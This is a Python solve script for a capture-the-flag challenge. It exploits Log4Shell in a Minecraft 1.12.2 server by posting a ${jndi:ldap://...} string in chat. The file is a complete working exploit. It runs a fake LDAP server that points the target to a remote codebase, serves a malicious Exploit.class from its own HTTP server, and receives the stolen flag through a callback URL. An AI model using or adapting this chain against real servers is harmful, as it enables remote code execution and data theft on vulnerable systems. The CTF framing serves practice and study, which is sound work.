#!/usr/bin/env python3
"""SilentChunk solve: Log4Shell through the Minecraft 1.12.2 chat.

    python3 solve.py <target host> <target port> <callback host> [--ldap-port 1389] [--http-port 8000]

<callback host> must be reachable *from the target* (a public IP/VPS during the CTF): this
script listens there on --ldap-port (fake LDAP returning a javaNamingReference) and
--http-port (serves Exploit.class, receives the flag on /flag?d=...). Needs Exploit.class
next to it: `javac -source 8 -target 8 Exploit.java` (any JDK >= 8; JDK 8 used for tests).

Steps: log in offline (online-mode=false, any name), say ${jndi:ldap://<cb>:<ldap>/x} in the
chat, the server's log4j 2.8.1 resolves it, fetches the reference, loads Exploit from our
HTTP server (trustURLCodebase is on), Exploit cats /flag.txt and calls us back.
Stdlib only.
"""
import argparse
import http.server
import os
import socket
import socketserver
import struct
import sys
import threading
import urllib.parse
import zlib

HERE = os.path.dirname(os.path.abspath(__file__))
FLAG = {}
GOT = threading.Event()


# --- fake LDAP (just enough BER for JNDI's bind + base search) ------------------------------

def ber_len(n):
    if n < 0x80:
        return bytes([n])
    b = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(b)]) + b


def tlv(tag, body):
    return bytes([tag]) + ber_len(len(body)) + body


def ostr(s):
    return tlv(0x04, s.encode())


def read_tlv(sock):
    head = sock.recv(2)
    if len(head) < 2:
        return None
    n = head[1]
    if n & 0x80:
        n = int.from_bytes(sock.recv(n & 0x7F), "big")
    body = b""
    while len(body) < n:
        chunk = sock.recv(n - len(body))
        if not chunk:
            return None
        body += chunk
    return head[0], body


def ldap_handler(codebase):
    class H(socketserver.BaseRequestHandler):
        def handle(self):
            while True:
                msg = read_tlv(self.request)
                if msg is None:
                    return
                body = msg[1]
                # messageID INTEGER, then the protocolOp
                id_len = body[1]
                msgid = body[2:2 + id_len]
                op = body[2 + id_len]
                mid = tlv(0x02, msgid)
                if op == 0x60:  # BindRequest -> BindResponse success
                    res = tlv(0x61, b"\x0a\x01\x00" + ostr("") + ostr(""))
                    self.request.sendall(tlv(0x30, mid + res))
                elif op == 0x63:  # SearchRequest -> one entry + done
                    print("[ldap] search from %s" % self.client_address[0], flush=True)
                    attrs = b"".join(
                        tlv(0x30, ostr(k) + tlv(0x31, ostr(v))) for k, v in [
                            ("javaClassName", "Exploit"),
                            ("javaCodeBase", codebase),
                            ("objectClass", "javaNamingReference"),
                            ("javaFactory", "Exploit"),
                        ])
                    entry = tlv(0x64, ostr("x") + tlv(0x30, attrs))
                    done = tlv(0x65, b"\x0a\x01\x00" + ostr("") + ostr(""))
                    self.request.sendall(tlv(0x30, mid + entry) + tlv(0x30, mid + done))
                else:  # unbind / abandon
                    return
    return H


class HTTP(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        if u.path.endswith("/flag"):
            FLAG["v"] = urllib.parse.parse_qs(u.query).get("d", ["?"])[0]
            GOT.set()
            body = b"ok"
        elif u.path.endswith("/Exploit.class"):
            print("[http] Exploit.class fetched by %s" % self.client_address[0], flush=True)
            with open(os.path.join(HERE, "Exploit.class"), "rb") as f:
                body = f.read()
        else:
            self.send_error(404)
            return
        self.send_response(200)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


# --- minimal Minecraft 1.12.2 client (protocol 340, offline login) --------------------------

def varint(n):
    out = b""
    n &= 0xFFFFFFFF
    while True:
        b = n & 0x7F
        n >>= 7
        out += bytes([b | (0x80 if n else 0)])
        if not n:
            return out


def mcstr(s):
    b = s.encode()
    return varint(len(b)) + b


class MC:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=15)
        self.threshold = -1
        self.host, self.port = host, port

    def read_varint(self, data=None):
        n = shift = 0
        while True:
            b = self.s.recv(1) if data is None else bytes([data.pop(0)])
            if not b:
                raise EOFError("connection closed")
            n |= (b[0] & 0x7F) << shift
            shift += 7
            if not b[0] & 0x80:
                return n

    def send(self, pid, payload=b""):
        data = varint(pid) + payload
        if self.threshold >= 0:
            data = varint(0) + data  # never bother compressing what we send
        self.s.sendall(varint(len(data)) + data)

    def recv(self):
        n = self.read_varint()
        data = b""
        while len(data) < n:
            chunk = self.s.recv(n - len(data))
            if not chunk:
                raise EOFError("connection closed")
            data += chunk
        buf = bytearray(data)
        if self.threshold >= 0:
            if self.read_varint(buf):
                buf = bytearray(zlib.decompress(bytes(buf)))
        pid = self.read_varint(buf)
        return pid, bytes(buf)

    def login(self, name):
        self.send(0x00, varint(340) + mcstr(self.host) + struct.pack(">H", self.port) + varint(2))
        self.send(0x00, mcstr(name))
        while True:
            pid, body = self.recv()
            if pid == 0x03:
                self.threshold = self.read_varint(bytearray(body))
            elif pid == 0x02:  # Login Success
                break
            elif pid == 0x00:
                raise RuntimeError("disconnected at login: %r" % body)
        # The server only switches its decoder to the play state when it sends Join Game: a
        # chat packet sent before that is read as a login packet ("Bad packet id 2").
        while self.recv()[0] != 0x23:
            pass

    def chat(self, msg):
        self.send(0x02, mcstr(msg))

    def pump(self, until):
        """Answer keep-alives until `until` is set (or the server drops us)."""
        self.s.settimeout(1)
        while not until.is_set():
            try:
                pid, body = self.recv()
            except socket.timeout:
                continue
            if pid == 0x1F:  # Keep Alive (long) -> serverbound 0x0B
                self.send(0x0B, body[:8])
            elif pid == 0x1A:  # Disconnect
                raise RuntimeError("kicked: %r" % body)


def main():
    ap = argparse.ArgumentParser(description=__doc__.split("\n")[0])
    ap.add_argument("target")
    ap.add_argument("port", type=int)
    ap.add_argument("callback", help="host/IP of this machine, as seen from the target")
    ap.add_argument("--ldap-port", type=int, default=1389)
    ap.add_argument("--http-port", type=int, default=8000)
    ap.add_argument("--name", default="steve")
    ap.add_argument("--timeout", type=int, default=60)
    a = ap.parse_args()
    if not os.path.exists(os.path.join(HERE, "Exploit.class")):
        sys.exit("Exploit.class missing: javac -source 8 -target 8 Exploit.java")

    socketserver.ThreadingTCPServer.allow_reuse_address = True
    codebase = "http://%s:%d/" % (a.callback, a.http_port)
    ldap = socketserver.ThreadingTCPServer(("0.0.0.0", a.ldap_port), ldap_handler(codebase))
    web = socketserver.ThreadingTCPServer(("0.0.0.0", a.http_port), HTTP)
    for srv in (ldap, web):
        threading.Thread(target=srv.serve_forever, daemon=True).start()

    mc = MC(a.target, a.port)
    mc.login(a.name)
    payload = "${jndi:ldap://%s:%d/x}" % (a.callback, a.ldap_port)
    print("[mc] logged in as %s, chat: %s" % (a.name, payload), flush=True)
    mc.chat(payload)
    t = threading.Timer(a.timeout, GOT.set)
    t.start()
    try:
        mc.pump(GOT)
    finally:
        t.cancel()
    if "v" not in FLAG:
        sys.exit("no callback within %ds" % a.timeout)
    print(FLAG["v"])


if __name__ == "__main__":
    main()
